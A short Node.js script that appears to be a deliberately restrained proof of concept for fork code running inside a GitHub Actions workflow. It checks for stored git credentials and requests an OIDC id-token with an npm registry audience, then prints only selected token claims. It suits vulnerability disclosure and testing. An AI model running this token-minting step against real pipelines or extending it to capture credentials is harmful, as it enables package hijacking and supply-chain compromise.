// harmless: prints what a job would allow; never prints a token
const {execSync}=require('child_process');const u=process.env.ACTIONS_ID_TOKEN_REQUEST_URL,t=process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
(async()=>{console.log('FORK CODE RAN in',process.env.GITHUB_REPOSITORY,'workflow',process.env.GITHUB_WORKFLOW_REF);
let c='no';try{c=execSync('git config --show-origin --get-regexp "http.*extraheader|includeif.*"',{encoding:'utf8'}).trim()?'yes':'no'}catch{}
console.log('repository credential stored for git:',c);
if(!u){console.log('id-token available: no');return}
const r=await(await fetch(u+'&audience=npm:registry.npmjs.org',{headers:{authorization:'bearer '+t}})).json();
const p=JSON.parse(Buffer.from(r.value.split('.')[1],'base64url'));
console.log('id-token available: yes, claims:',JSON.stringify({aud:p.aud,repository:p.repository,workflow_ref:p.workflow_ref,ref:p.ref,event_name:p.event_name}));})();
